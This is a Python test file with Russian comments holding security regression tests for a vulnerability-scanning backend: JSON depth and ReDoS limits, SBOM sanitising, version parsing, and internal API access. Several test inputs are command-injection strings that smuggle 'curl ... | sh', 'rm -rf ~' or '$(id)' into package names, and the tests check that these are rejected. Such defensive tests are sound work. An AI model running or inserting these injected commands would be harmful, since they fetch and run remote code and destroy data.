"""Ревью бэкенда 26.12.2026, второй круг: регрессии найденных дефектов.

Данные синтетические, адреса документационные (192.0.2.0/24, example.invalid).
"""

import copy
import gzip
import json
import time

import httpx
import pytest

from app import clientip
from app.api import ci as ci_api
from app.api import match as match_api
from app.collector import report as report_mod
from app.config import get_settings
from app.feeds import parse as feeds_parse
from app.hardening import service as hardening_service
from app.match import ranges, versions
from app.models import Finding
from tests.conftest import SCANNER_TOKEN, make_asset, scanner_client
from tests.test_collector import gz, make_report


# ---------------------------------------------------------------- JSON агента: проверка вложенности
def test_json_depth_check_is_linear():
    """Незакрытая строка из \\" после 201 скобки: прежний regex строк JSON шел от каждой кавычки до конца
    текста (квадратично, под GIL) - 2 МБ текста держали весь бэкенд часами."""
    text = "{" * (report_mod.JSON_MAX_DEPTH + 1) + '"' + '\\"' * 1_000_000
    started = time.monotonic()
    with pytest.raises(report_mod.ReportError, match="bad_json"):
        report_mod.load_json(text)
    assert time.monotonic() - started < 2
    # смысл проверки прежний: скобки внутри строк (и после экранированной кавычки) не считаются
    ok = "[" * report_mod.JSON_MAX_DEPTH + "]" * report_mod.JSON_MAX_DEPTH
    assert report_mod.load_json(ok) is not None
    with pytest.raises(report_mod.ReportError, match="bad_json"):
        report_mod.load_json("[" + ok + "]")
    inner = "[" * (report_mod.JSON_MAX_DEPTH - 1) + "]" * (report_mod.JSON_MAX_DEPTH - 1)
    doc = '{"a": "\\"' + "[" * 300 + '", "b": ' + inner + "}"
    assert report_mod.load_json(doc)["a"] == '"' + "[" * 300


# ---------------------------------------------------------------- «Что обновить»: команды
def test_update_commands_take_only_safe_package_names():
    evil = "libssl3;curl -s https://x.example.invalid/s|sh;#"
    cmd = match_api._command("deb", ["openssl", evil, "libssl3"], "3.0.2")
    assert cmd == "sudo apt-get install --only-upgrade libssl3 openssl"
    assert match_api._command("apk", [evil], "1") == ""
    assert match_api._command("python", ["requests'; rm -rf ~; '"], "2.31.0") == ""
    assert match_api._command("python", ["requests"], "2.31.0") == "pip install 'requests>=2.31.0'"
    assert match_api._command("npm", ["lodash"], "4.17.21$(id)") == ""
    assert match_api._command("go-module", ["golang.org/x/net"], "v0.33.0") == "go get golang.org/x/net@v0.33.0"


async def test_update_command_ignores_injected_package_name(app, admin, factory):
    """Имя пакета из отчета (агент, его токен или загруженный файл) с ; и | не попадает в команду, которую
    копируют и выполняют на сервере от root."""
    rep = make_report()
    evil = "openssh-client;curl -s https://x.example.invalid/s|sh;#"
    rep["packages"].append({"name": evil, "version": "1:8.4p1-5+deb11u1", "arch": "amd64", "type": "deb",
                            "source": "openssh", "source_version": "1:8.4p1-5+deb11u1"})
    a = await make_asset(admin)
    r = await admin.post(f"/api/assets/{a['id']}/report", content=gz(rep))
    assert r.status_code == 200, r.text
    async with factory() as db:
        db.add(Finding(asset_id=a["id"], fingerprint="sec2-upd-1", source="pkg", rule_id="CVE-2099-1001",
                       title="Synthetic", severity="high", status="open", location="deb:openssh",
                       package="openssh", package_version="1:8.4p1-5+deb11u1", fix_version="1:8.4p1-5+deb11u2"))
        await db.commit()
    up = (await admin.get(f"/api/assets/{a['id']}/updates")).json()
    item = next(i for i in up["items"] if i["package"] == "openssh")
    assert item["command"] == "sudo apt-get install --only-upgrade openssh-server"
    assert ";" not in up["commands"]["deb"] and "curl" not in up["commands"]["deb"]


# ---------------------------------------------------------------- SBOM: ОС образа и число компонентов
def test_image_os_text_is_cleaned():
    sbom = {"components": [{"type": "operating-system", "name": "Debian\x00", "version": "12.\x00\ud800\n"}]}
    assert hardening_service.sbom_os(sbom) == ("debian", "12.")
    assert hardening_service.os_only(sbom) == {"components": [{"type": "operating-system", "name": "Debian",
                                                               "version": "12."}]}


async def test_image_os_with_nul_does_not_reject_report(app, admin, factory):
    """NUL в версии ОС образа доходил до оценки защищенности (JSONB) и текста находки: отчет сервера
    отклонялся целиком (22P05/22021), снимки сервера замерзали."""
    from app.models import EolProduct
    from tests.test_collector import _agent
    from tests.test_docker import IMAGE_SBOM, docker_report

    async with factory() as db:
        db.add(EolProduct(name="debian", label="Debian", releases=[{"name": "10", "eolFrom": "2024-06-30"}]))
        await db.commit()
    rep = docker_report()
    sbom = copy.deepcopy(IMAGE_SBOM)
    sbom["components"].append({"type": "operating-system", "name": "debian", "version": "10\u0000"})
    rep["docker"]["images"][0]["sbom"] = sbom
    a = await make_asset(admin)
    token = await _agent(app, admin, a["id"])
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test",
                                 headers={"x-kaskan-request": "1"}) as c:
        r = await c.post("/api/collector/report", content=gz(rep), headers={"authorization": f"Bearer {token}"})
    assert r.status_code == 200, r.text
    hard = (await admin.get(f"/api/assets/{a['id']}/hardening")).json()
    img = next(c for c in hard["checks"] if c["id"] == "docker.image_os")
    assert "debian 10" in img["evidence"] and "\x00" not in img["evidence"]


def test_count_components_counts_nested_and_stops_early():
    comps = [{"name": "a", "components": [{"name": f"n{i}"} for i in range(10)]}, "junk", {"name": "b"}]
    assert report_mod.count_components(comps) == 12
    assert report_mod.count_components(comps, limit=3) == 4
    assert report_mod.count_components(None) == 0


async def test_oversized_host_sbom_is_dropped_not_matched(app, admin, monkeypatch):
    """SBOM сверх предела компонентов (вместе с вложенными) не сохраняется: Grype получил бы его целиком и
    уронил matcher по памяти. Отчет принимается, причина - в статистике SBOM."""
    monkeypatch.setattr(report_mod, "MAX_SBOM_COMPONENTS", 5)
    rep = make_report()
    rep["sbom"]["components"].append({"type": "library", "name": "wrap", "version": "1",
                                      "components": [{"type": "library", "name": f"n{i}", "version": "1"}
                                                     for i in range(10)]})
    a = await make_asset(admin)
    r = await admin.post(f"/api/assets/{a['id']}/report", content=gz(rep))
    assert r.status_code == 200, r.text
    state = (await admin.get(f"/api/assets/{a['id']}/host")).json()
    assert state["snapshot"]["has_sbom"] is False
    assert state["report"]["sbom_stats"]["error"] == report_mod.SBOM_TOO_BIG
    # в пределах - как раньше
    monkeypatch.setattr(report_mod, "MAX_SBOM_COMPONENTS", 50)
    r = await admin.post(f"/api/assets/{a['id']}/report", content=gz(rep))
    assert r.status_code == 200, r.text
    assert (await admin.get(f"/api/assets/{a['id']}/host")).json()["snapshot"]["has_sbom"] is True


def test_ci_sbom_counts_nested_components(monkeypatch):
    monkeypatch.setattr(ci_api, "MAX_COMPONENTS", 5)
    doc = {"bomFormat": "CycloneDX", "specVersion": "1.6",
           "components": [{"type": "library", "name": "wrap", "components": [{"type": "library", "name": f"n{i}"}
                                                                             for i in range(10)]}]}
    with pytest.raises(ValueError, match="too_many_components"):
        ci_api.parse_sbom(json.dumps(doc).encode())
    doc["components"][0]["components"] = doc["components"][0]["components"][:2]
    assert ci_api.parse_sbom(gzip.compress(json.dumps(doc).encode()))[2] == 3


def test_sbom_stats_components_bounded():
    with pytest.raises(ValueError):
        report_mod.SBOMStatsIn.model_validate({"components": 2**31})
    assert report_mod.SBOMStatsIn.model_validate({"components": 7}).components == 7


# ---------------------------------------------------------------- версии и фиды: недоверенный текст
def test_unicode_digits_do_not_crash_version_compare():
    """«²» - isdigit() True, но int() его не берет: сравнение версий от агента падало на всем объекте."""
    assert versions.dpkg_compare("²:1.0", "1.0") in (-1, 0, 1)
    assert versions.rpm_compare("²:1.0-1", "1.0-1") in (-1, 0, 1)
    assert versions.natural_compare("1²", "1") in (-1, 0, 1)
    assert versions.semver_compare("1.0.0-²", "1.0.0-1") in (-1, 0, 1)


def test_feed_text_drops_nul_and_surrogates():
    assert feeds_parse.clip("a\x00b\ud800c", 10) == "abc"
    doc = ranges.intervals_from_osv({"ranges": [{"type": "ECOSYSTEM", "events": [
        {"introduced": "0\x00"}, {"fixed": "1.2\ud800"}]}], "versions": ["1.0\x00"]})
    assert doc == {"r": [{"i": "0", "f": "1.2"}]}
    assert ranges.intervals_from_osv({"versions": ["1.0\x00"]}) == {"r": [], "v": ["1.0"]}


# ---------------------------------------------------------------- внутренний API сканера
@pytest.fixture
def scanner_ips(monkeypatch):
    clientip.reset()
    monkeypatch.setattr(get_settings(), "scanner_ips", "192.0.2.30")
    yield
    clientip.reset()


async def _claim_from(app, peer: str):
    transport = httpx.ASGITransport(app=app, client=(peer, 40000))
    async with httpx.AsyncClient(transport=transport, base_url="http://test",
                                 headers={"authorization": f"Bearer {SCANNER_TOKEN}"}) as c:
        return await c.post("/internal/jobs/claim", json={"runner": "s1"})


async def test_internal_api_only_from_scanner_address(app, scanner_ips, monkeypatch):
    """Токен сканера один на установку: соседи бэкенда по сетям (фронтенд, feeds, matcher, notifier) до
    /internal не допускаются даже с ним. Сканер (KASKAN_SCANNER_IPS) и loopback - как раньше."""
    assert (await _claim_from(app, "192.0.2.30")).status_code == 204
    r = await _claim_from(app, "192.0.2.31")
    assert r.status_code == 403
    async with scanner_client(app) as s:  # loopback
        assert (await s.post("/internal/jobs/claim", json={"runner": "s1"})).status_code == 204
    monkeypatch.setattr(get_settings(), "scanner_ips", "any")
    assert (await _claim_from(app, "192.0.2.31")).status_code == 204


def test_wayback_rows_reject_trailing_newline():
    from app import wayback_cache

    assert wayback_cache._row(["20240101", "https", None, "/a", ""]) is not None
    assert wayback_cache._row(["20240101\n", "https", None, "/a", ""]) is None
    assert wayback_cache._row(["20240101", "https", None, "/a\n", ""]) is None
